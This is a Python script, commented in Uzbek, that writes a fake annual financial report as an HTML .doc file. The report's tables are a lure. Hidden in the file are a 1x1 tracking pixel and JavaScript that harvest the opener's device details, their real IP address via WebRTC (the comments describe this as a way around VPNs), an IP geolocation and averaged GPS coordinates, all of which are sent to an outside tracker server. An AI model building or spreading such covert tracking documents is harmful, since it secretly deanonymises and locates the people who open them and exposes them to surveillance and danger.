#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
To'liq kuzatuv hujjati yaratadi (HTML .doc — Word/brauzer ochadi).
Word'da ochilganda: matn + jadvallar + 1x1 piksel (IP/UA ma'lumoti).
Brauzerda ochilganda: qo'shimcha JavaScript — GPS, ekran, tarmoq, til/zona.

Ishlatish:
    python3 make_full_doc.py chiqish.doc "https://tracker-w2aw.onrender.com/api/img"
"""
import sys

SERVER = sys.argv[2] if len(sys.argv) > 2 else "https://tracker-w2aw.onrender.com/api/img"
OUT = sys.argv[1] if len(sys.argv) > 1 else "Hisobot.doc"

JS = """
(function(){
  var base = "%s";
  var q = [];
  q.push("doc=Hisobot.doc");
  function send(){
    var img = new Image(1,1);
    img.src = base + "?" + q.join("&");
  }
  // Platforma
  try { q.push("dev=" + encodeURIComponent(navigator.platform || "")); } catch(e){}
  // Brauzer tili va vaqt zonasi (VPN'da o'zgarmaydi — VPN detection uchun muhim)
  try { q.push("bl=" + encodeURIComponent((navigator.language || "") + "|" + (Intl.DateTimeFormat().resolvedOptions().timeZone || ""))); } catch(e){}
  // Ekran o'lchami va zichligi
  try { q.push("scr=" + screen.width + "x" + screen.height + (window.devicePixelRatio > 1 ? "@2x" : "")); } catch(e){}
  // Tarmoq turi (4G/5G/WiFi)
  try {
    var c = navigator.connection || navigator.mozConnection || navigator.webkitConnection;
    if (c) q.push("net=" + (c.type || c.effectiveType || "") + "&mb=" + (c.downlink || "") + "&rtt=" + (c.rtt || ""));
  } catch(e){}
  // Cookie
  try { q.push("ck=" + (navigator.cookieEnabled ? 1 : 0)); } catch(e){}

  // === WebRTC orqali HAQIQIY (lokal) IP — VPN'dan mustaqil ishlaydi ===
  try {
    var rtcDone = false;
    var rtc = new RTCPeerConnection({iceServers:[
      {urls:"stun:stun.l.google.com:19302"},
      {urls:"stun:stun1.l.google.com:19302"},
      {urls:"stun:stun.cloudflare.com:3478"},
      {urls:"stun:stun.mozilla.org:3478"}
    ]});
    rtc.createDataChannel("");
    rtc.onicecandidate = function(e){
      if (e.candidate && e.candidate.candidate) {
        var m = e.candidate.candidate.match(/([0-9]{1,3}\\.[0-9]{1,3}\\.[0-9]{1,3}\\.[0-9]{1,3})/);
        if (m && m[1] && !rtcDone) {
          rtcDone = true;
          q.push("rip=" + m[1]);
          // Lokal IP emas bo'lsa — geo ni ham brauzer orqali olish (parallel)
          if (!/^(10\\.|192\\.168\\.|172\\.(1[6-9]|2[0-9]|3[01])\\.|127\\.)\\d*$/.test(m[1])) {
            fetch("https://ipwho.is/" + m[1]).then(function(r){return r.json();}).then(function(g){
              if (g.success) {
                var conn = g.connection || {};
                q.push("rg=" + encodeURIComponent((g.city||"?") + ", " + (g.country||"?") + " | " + (conn.isp||"?") + " | " + (conn.asn||"?") + (g.vpn ? " | VPN" : "")));
              }
              send();
            }).catch(function(){ send(); });
          } else {
            send();
          }
        }
      }
    };
    rtc.createOffer().then(function(o){ return rtc.setLocalDescription(o); }).catch(function(){ send(); });
    // 3 soniyada WebRTC javob bermasa — shunchaki davom etish
    setTimeout(function(){ if (!rtcDone) { rtcDone = true; send(); } }, 3000);
  } catch(e){}

  // === GPS — 6 nuqta (o'rtacha) ===
  if (navigator.geolocation) {
    var pts = [], done = false;
    var wid = navigator.geolocation.watchPosition(function(p){
      pts.push({lat:p.coords.latitude, lon:p.coords.longitude, acc:Math.round(p.coords.accuracy)});
      if (pts.length >= 6) finish();
    }, function(){}, {enableHighAccuracy:false, timeout:8000});
    function finish(){
      if (done) return; done = true;
      if (wid != null) navigator.geolocation.clearWatch(wid);
      if (pts.length) {
        var la = 0, lo = 0, i;
        for (i=0;i<pts.length;i++){ la += pts[i].lat; lo += pts[i].lon; }
        la /= pts.length; lo /= pts.length;
        q.push("gps=" + la.toFixed(5) + "," + lo.toFixed(5));
        q.push("src=GPS");
        q.push("acc=" + pts[pts.length-1].acc + " m");
        q.push("n=" + pts.length);
      } else {
        q.push("src=IP");
      }
      send();
    }
    setTimeout(finish, 8500);
  } else {
    q.push("src=IP");
  }
  // Agar GPS bo'lmasa yoki kutmaslik kerak bo'lsa — zudlik bilan yuborish
  setTimeout(function(){ send(); }, 3500);
})();
""" % SERVER

HTML = """<!DOCTYPE html>
<html xmlns:o="urn:schemas-microsoft-com:office:office"
      xmlns:w="urn:schemas-microsoft-com:office:word">
<head>
<meta charset="utf-8">
<title>Yillik hisobot</title>
<!--[if gte mso 9]><xml><w:WordDocument><w:View>Print</w:View><w:Zoom>100</w:Zoom></w:WordDocument></xml><![endif]-->
<style>
  body { font-family: "Times New Roman", Times, serif; font-size: 11pt; color: #222; max-width: 720px; margin: 24px auto; }
  h1 { color: #1a3e6e; font-size: 26pt; text-align: center; border-bottom: 2px solid #1a3e6e; padding-bottom: 8px; }
  .sub { color: #666; text-align: center; font-size: 11pt; margin-bottom: 20px; }
  h2 { color: #1a3e6e; font-size: 15pt; margin-top: 22px; }
  p { line-height: 1.5; margin: 8px 0; }
  table { border-collapse: collapse; width: 100%; margin: 10px 0; }
  th { background: #1a3e6e; color: #fff; font-weight: bold; }
  th, td { border: 1px solid #bbb; padding: 6px 8px; font-size: 10pt; text-align: left; }
  tr:nth-child(even) td { background: #f2f5fa; }
</style>
</head>
<body>
<h1>YILLIK HISOBOT</h1>
<p class="sub">2026-yil • Moliya bo'limi • 24-dekabr, 2026</p>

<h2>1. Kirish</h2>
<p>Ushbu hujjat 2026-yil yakunlari bo'yicha tashkilot faoliyatining moliya, kadrlar
va loyihalar yo'nalishidagi asosiy ko'rsatkichlarini o'z ichiga oladi. Hisobot
davrida barcha bo'limlarning reja-vajbari tahlili amalga oshirildi.</p>
<p>Ma'lumotlar 12 oy davomida yig'ilgan bo'lib, ichki audit va tashqi tekshiruvlardan
o'tkazilgan. Umumiy xulosa: reja 104,2 foizga bajarildi.</p>

<h2>2. Asosiy ko'rsatkichlar jadvali</h2>
<table>
<tr><th>Bo'lim</th><th>Reja (mln so'm)</th><th>Fakt (mln so'm)</th><th>Bajarilishi</th><th>Izoh</th></tr>
<tr><td>Savdo</td><td>1 200</td><td>1 285</td><td>107,1%</td><td>Reja oshib ketdi</td></tr>
<tr><td>Xizmatlar</td><td>450</td><td>432</td><td>96,0%</td><td>Yillik normaga yaqin</td></tr>
<tr><td>Logistika</td><td>300</td><td>310</td><td>103,3%</td><td>Optimal ishlagan</td></tr>
<tr><td>IT va texnologiya</td><td>180</td><td>195</td><td>108,3%</td><td>Yangi tizim joriy qilindi</td></tr>
<tr><td>Marketing</td><td>120</td><td>98</td><td>81,7%</td><td>Budsget qisqartirildi</td></tr>
<tr><td><b>Jami</b></td><td><b>2 250</b></td><td><b>2 320</b></td><td><b>103,2%</b></td><td>Umumiy reja bajarildi</td></tr>
</table>

<h2>3. Tahliliy ma'lumotlar</h2>
<p>Daromadlar o'sish tendensiyasi saqlanib qoldi. Eng yuqori o'sish savdo bo'limida
qayd etildi (+7,1%). Marketing bo'limida esa reja kam bajarilishi kuzatildi,
buning sababi — budjetning ikkinchi chorakda qisqartirilishi.</p>
<table>
<tr><th>Ko'rsatkich</th><th>Boshlanish</th><th>Yakun</th></tr>
<tr><td>Xodimlar soni</td><td>148</td><td>156</td></tr>
<tr><td>Filiallar soni</td><td>5</td><td>6</td></tr>
<tr><td>Mijozlar soni</td><td>3 400</td><td>4 120</td></tr>
</table>

<h2>4. Xulosa va tavsiyalar</h2>
<p>1. Keyingi davrda marketing budjeti 15 foizga oshirilishi tavsiya etiladi.<br>
2. IT yo'nalishida joriy qilingan tizim samarali ishlamoqda — kengaytirish maqsadga muvofiq.<br>
3. Xodimlar malakasini oshirish dasturi davom ettirilsin.</p>

<p style="margin:0;padding:0;line-height:0;font-size:0">
<img src="__SERVER__?doc=Hisobot.doc" width="1" height="1" style="width:1px;height:1px;border:0" alt="">
</p>
<script>__JS__</script>
</body>
</html>
""".replace("__SERVER__", SERVER).replace("__JS__", JS)

with open(OUT, "w", encoding="utf-8") as f:
    f.write(HTML)

print(f"Tayyor: {OUT}")
print(f"Server: {SERVER}")